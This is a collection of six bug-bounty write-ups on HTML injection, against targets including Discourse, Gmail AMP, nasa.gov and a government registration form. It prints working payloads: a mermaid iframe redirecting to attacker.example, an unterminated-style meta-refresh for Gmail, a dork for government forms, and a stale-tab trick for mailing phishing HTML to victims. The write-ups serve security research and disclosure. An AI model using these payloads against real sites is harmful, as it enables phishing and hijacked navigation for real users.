# HTML Injection — Techniques

6 step-by-step write-ups.

## Stored HTML injection and then XSS in a profile bio field

**Target:** Private program (dummy.com) - profile bio

**Severity/Bounty:** Not stated (duplicate)

1. After registration, test every free-text profile field. In the bio, an `<img src=x>` payload is stored and rendered - no popup, but the tag survived, which means HTML is interpreted.
2. Confirm with basic tags (`<b>`, `<a href>`): they render in the bio as HTML, so the field is a stored HTML injection.
3. Escalate to XSS: adjust the payload for the surrounding context (attribute vs element) until the handler fires - the author got a working XSS payload after iterating.
4. Report both issues (they were duplicates, but the pattern is the useful part): HTMLi in the bio enables phishing links on the trusted origin; XSS makes it session theft.
5. Also check other users' view of the bio (stored) and any export/email rendering of the profile.
Root cause: The bio field stores user input and renders it as HTML without encoding, so tags and event handlers execute wherever the profile is displayed.

> Source: https://medium.com/@althafaluvi29/story-of-stored-html-injection-7e04e4a52916

---

## HTML injection in a government registration form: the name field was rendered into the notification email

**Target:** TRAI (smsheader.trai.gov.in) - Indian government registration page

**Severity/Bounty:** Not stated (fixed after report)

1. Find registration pages with a dork: `site:*.*gov.in inurl:register` (this lane only where dorks are permitted).
2. The page has a "Fill your basic information" form with an email field and a name field.
3. Put HTML in the name field instead of a name and submit the form to an address you control.
4. The notification email arrives with your HTML rendered - tags and markup executed/displayed as HTML in the mailbox.
5. Confirm the impact: the mail comes from the government domain, so the injected content carries the domain's reputation (phishing links, images, disinformation) and can be sent to any address you type in the email field.
6. Report to the site owner and the national CERT; the field was patched to encode output.
7. Root lesson: any user-controlled value that lands in an outbound email template is an injection sink - test name/company/subject fields, not just the message body.
Root cause: The registration form reflects the name field into the notification email body without HTML encoding, so an attacker can send branded phishing content from the government domain to arbitrary recipients.

> Source: https://systemweakness.com/html-injection-on-one-of-the-indian-governments-official-domain-2a30bfd45b29

---

## Discourse CVE-2022-46180: mermaid markdown iframe injection chained to a permanent open redirect

**Target:** Discourse forum (redacted) - CVE-2022-46180

**Severity/Bounty:** Medium (CVE, vendor-acknowledged)

1. Register two accounts on a Discourse instance with the mermaid markdown feature enabled: account A posts, account B reads.
2. Host a page that runs `window.top.location.replace('https://attacker.example')` inside `try{}` and a `document.write` fallback link inside `catch{}`.
3. As account A, post a comment whose mermaid block closes out of the diagram and injects the iframe: a mermaid fenced block followed by `Class08 <--> C2: Cool label<iframe/src='https://attacker.example/'>`.
4. Open the thread as account B: the iframe loads and, because `window.top.location.replace()` targets the top frame, the whole Discourse page navigates to the attacker site - and the redirect persists for every viewer of the stored post.
5. The iframe alone is stored HTML injection (integrity); the top-frame redirect upgrades it to a persistent open redirect (integrity + availability), which is why the rating moved to medium.
6. Report the injection point (mermaid/markdown renderer), the exact payload and the top-frame redirect chain; assigned CVE-2022-46180.
Root cause: Discourse's mermaid markdown output was rendered without sanitising embedded HTML, so a comment could inject an iframe whose script navigated the top-level window away from the forum for every viewer of the thread.

> Source: https://shahjerry33.medium.com/stored-iframe-injection-permanent-open-redirection-zero-day-ce7cd15903ac

---

## Gmail AMP for Email: an unterminated </style reaches the parser and injects a meta-refresh ($6,000)

**Target:** Gmail AMP for Email (Google VRP)

**Severity/Bounty:** $6,000 ($5,000 + $1,000 bonus)

1. Build a valid AMP4Email document (`<html a4email>`, `<meta charset="utf-8">`, `cdn.ampproject.org/v0.js` async script, `amp4email-boilerplate`) and deliver it to your own Gmail account or open it in the AMP playground.
2. Study the two earlier public bypasses (Bentkowski's DOM clobbering, Adico's `\000079` in a CSS selector that decoded into a closing tag). Google's fix encoded `<`/`>` inside quoted strings only.
3. Fuzz `<>` in different positions: property values after a declaration accept arbitrary text, but a well-formed closing tag is still rejected.
4. The working trick is an unterminated `</style` - no `>`. Gmail's parser still treats it as the end of the style element and auto-generates closing tags for whatever follows.
5. Payload: `style>a{font-family:'asdqwe'</style</head><body><style/><meta http-equiv="refresh" content="10;url=data:text/html,<h1>HELLO!!</h1><script>alert()</script>"/>`.
6. Gmail's CSP blocks the inline script, so the executable impact is the 10-second meta-refresh to a `data:` or attacker page - HTML injection plus open redirect/phishing inside the Gmail origin. Reported January 2023, paid $6,000.
Root cause: Gmail's AMP4Email sanitiser looked for well-formed closing tags, so an unterminated `</style` escaped the check while the HTML parser still ended the style element and rendered the injected markup in the message body.

> Source: https://asdqw3.medium.com/xss-in-gmail-dynamic-email-amp-for-email-3872d6052a0d

---

## An unverified e-mail change plus a stale tab sent injected HTML from the official support mailbox to the victim

**Target:** Private company support portal (bug bounty)

**Severity/Bounty:** High (identity theft / phishing from the company's own address)

1. Put an HTML payload in the name field and open a support case: the first notification e-mail came out clean (the template escaped it), so the injection appeared to fail.
2. Add a comment to the case: the update e-mail now carries the injected HTML - the comment template renders it. The e-mail comes from the official `support@company.com` address, which is what makes it dangerous.
3. The remaining question is how to aim it at someone else. Changing your own account e-mail to the victim's address triggers a verification prompt, and the support-case tab reloads into the "verify your e-mail" state - so the obvious route fails.
4. Use two tabs: one on the profile page (change the e-mail there) and one already open on the support case. The profile tab refreshes and demands verification, but the support-case tab does not - it keeps working with the stale session.
5. Post the comment from the stale tab: the update e-mail, with your injected HTML, is delivered to the victim's address, from the company's official support mailbox.
6. Report the whole chain: HTML injection in a notification template, an e-mail change that takes effect (or is at least not enforced) without verification, and a session that stays usable in another tab after the profile demands re-verification.
Root cause: The support notification template rendered user-supplied HTML and was sent from the company's official mailbox, and the email change plus the stale-tab session let an attacker aim that mail at a third party.

> Source: https://hamzadzworm.medium.com/misconfiguration-lead-to-company-identity-theft-via-bypass-email-verification-0dd60b61d943

---

## HTML Injection on nasa.gov search

**Target:** nasa.gov (NASA, via Bugcrowd)

**Severity/Bounty:** P5

1. NASA's main site shipped a new search bar; submit a random string and observe the query reflected in the results page.
2. Basic XSS payloads (<script>, <img onerror>) are blocked.
3. Enumerate which HTML tags pass: <i> renders italic - arbitrary tags are accepted.
4. <a href=https://google.com>aaa</a> renders a working anchor - HTML injection confirmed.
5. javascript: in href is blocked, but ftp:// is accepted - a crafted ftp:// anchor can be pushed to victims (phishing vector).

Root cause: Search query reflected without output encoding; the filter blocks script execution but allows arbitrary HTML elements including anchors with non-http schemes.

> Source: https://medium.com/@boogsta/html-injection-on-nasa-gov-91b1d3602ea0
